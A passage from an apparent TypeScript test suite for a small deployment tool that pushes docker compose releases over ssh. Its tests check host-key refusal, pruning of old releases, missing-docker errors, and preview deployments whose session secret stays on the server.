    expect((await b.push({ unlock: true })).code).toBe(0);
    expect(existsSync(join(b.box, "srv", "my-app", ".deploy-lock"))).toBe(false);
    expect((await b.push()).code).toBe(0);
  });

  test("a host whose key is not known is not pushed to", async () => {
    const b = makeBox();
    for (const [fail, code] of [["hostkey", "BORGO_E8005"], ["changed", "BORGO_E8005"], ["auth", "BORGO_E8006"]] as const) {
      const r = await b.push({}, { FAKE_SSH_FAIL: fail });
      expect(r.error?.code).toBe(code);
      expect(r.error!.message).toContain("nothing was pushed");
    }
    expect(existsSync(join(b.box, "srv"))).toBe(false);
    expect(b.dockerLog()).toEqual([]);
    // told to take a new key, it says so aloud and asks ssh for exactly that
    const r = await b.push({ acceptNewHostKey: true });
    expect(r.code).toBe(0);
    expect(r.out).toContain("--accept-new-host-key");
    expect(b.sshLog().at(-1)!.join(" ")).toContain("StrictHostKeyChecking=accept-new");
  });

  test("the old releases are taken away past --keep, never the one that runs or the one before", async () => {
    const b = makeBox();
    const ids: string[] = [];
    for (let i = 0; i < 5; i++) {
      edit(b, `v${i}`, `v${i}`);
      expect((await b.push({ keep: 3 })).code).toBe(0);
      ids.push(b.read("current"));
    }
    expect(readdirSync(join(b.box, "srv", "my-app", "releases")).sort()).toEqual(ids.slice(2));
    expect(b.read("previous")).toBe(ids[3]!);
  });

  test("a box without docker is said so, and nothing is uploaded", async () => {
    const b = makeBox();
    const r = await b.push({}, { FAKE_NO_COMPOSE: "1" });
    // the stand-in answers an empty version: no compose
    expect(r.error?.code).toBe("BORGO_E8007");
    expect(existsSync(join(b.box, "srv", "my-app", "releases"))).toBe(false);
  });

  test("a preview is a copy under its own folder, project, port and secret, and is taken away whole", async () => {
    const b = makeBox();
    expect((await b.push()).code).toBe(0);
    const live = b.read("current");
    const old = await b.push({ preview: "pr-42", previewPort: 3101 }, { FAKE_COMPOSE_VERSION: "2.20.0" });
    expect(old.error?.code).toBe("BORGO_E8007");
    const r = await b.push({ preview: "pr-42", previewPort: 3101 });
    expect(r.error?.message).toBeUndefined();
    const dir = join(b.box, "srv", "my-app", "previews", "pr-42");
    const id = readFileSync(join(dir, "current"), "utf8").trim();
    expect(readFileSync(join(dir, "releases", id, ".borgo-deploy", "preview.yml"), "utf8")).toContain('"127.0.0.1:3101:3000"');
    // its own secret, made on the box: never sent, never printed
    const env = readFileSync(join(dir, ".env"), "utf8");
    expect(env).toMatch(/^SESSION_SECRET=[A-Za-z0-9+/=]{40,}\n$/);
    expect(r.out).not.toContain(env.trim().slice("SESSION_SECRET=".length));
    for (const argv of b.sshLog()) expect(argv.join(" ")).not.toContain(env.trim().slice("SESSION_SECRET=".length));
    expect(b.dockerLog().at(-1)).toBe(
      `${id} docker compose --env-file ${b.path}/previews/pr-42/.env -p my-app-preview-pr-42 -f docker-compose.yml -f .borgo-deploy/preview.yml up -d --remove-orphans --wait --wait-timeout 30`,
    );
    // the live site was not touched
    expect(b.read("current")).toBe(live);
    const gone = await b.push({ preview: "pr-42", remove: true });
    expect(gone.code).toBe(0);
    expect(existsSync(dir)).toBe(false);
    expect(b.dockerLog().at(-1)).toContain("-p my-app-preview-pr-42 -f docker-compose.yml -f .borgo-deploy/preview.yml down -v --remove-orphans");
    expect(b.read("current")).toBe(live);
  });
});

test.skipIf(boxed)("the end-to-end pushes were skipped: this machine has no sh or no git", () => {
  expect(boxed).toBe(false);
});
